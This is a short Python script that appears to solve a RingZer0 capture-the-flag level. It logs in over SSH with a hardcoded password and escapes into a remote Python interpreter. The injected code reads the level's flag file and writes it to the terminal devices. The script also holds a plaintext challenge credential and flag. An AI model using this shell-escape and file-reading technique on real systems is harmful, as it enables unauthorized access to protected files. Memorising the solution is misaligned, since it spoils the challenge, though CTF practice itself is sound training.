#!/usr/bin/env python3
import os
import re
import time

import paramiko


HOST = "challenges.ringzer0ctf.com"
PORT = 10220
USER = "level3"
PASSWORD = "FLAG-a78i8TFD60z3825292rJ9JK12gIyVI5P"
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9_{}-]+")


def read_some(chan, timeout=0.8):
    end = time.time() + timeout
    chunks = []
    while time.time() < end:
        while chan.recv_ready():
            chunks.append(chan.recv(8192).decode("utf-8", "replace"))
            end = time.time() + 0.2
        time.sleep(0.05)
    return "".join(chunks)


def main():
    nonce = os.environ.get("NONCE", "manual")
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        port=PORT,
        username=USER,
        password=PASSWORD,
        look_for_keys=False,
        allow_agent=False,
        timeout=20,
        auth_timeout=20,
        banner_timeout=20,
    )
    chan = client.invoke_shell(term="vt100", width=220, height=80)
    out = [read_some(chan, 1.5)]
    chan.send("python\n")
    out.append(read_some(chan, 0.5))
    code = """
import os,sys,time
flag=open('/home/level3/flag.txt').read().strip()
msg='TTY_NONCE=' + %r + '\\nFLAG=' + flag + '\\n'
for p in ['/dev/tty','/proc/self/fd/0','/proc/self/fd/1','/proc/self/fd/2']:
    try:
        f=open(p,'w',0) if sys.version_info[0] < 3 else open(p,'w',buffering=1)
        f.write('PATH=' + p + '\\n' + msg)
        f.close()
    except Exception:
        pass
raise SystemExit
""" % (nonce,)
    chan.send(code + "\n")
    out.append(read_some(chan, 3.0))
    chan.close()
    client.close()
    text = "".join(out)
    print(text)
    flags = sorted(set(FLAG_RE.findall(text)))
    if flags:
        print("FOUND=" + ",".join(flags))
        print("NONCE_SEEN=" + nonce)
        return 0
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
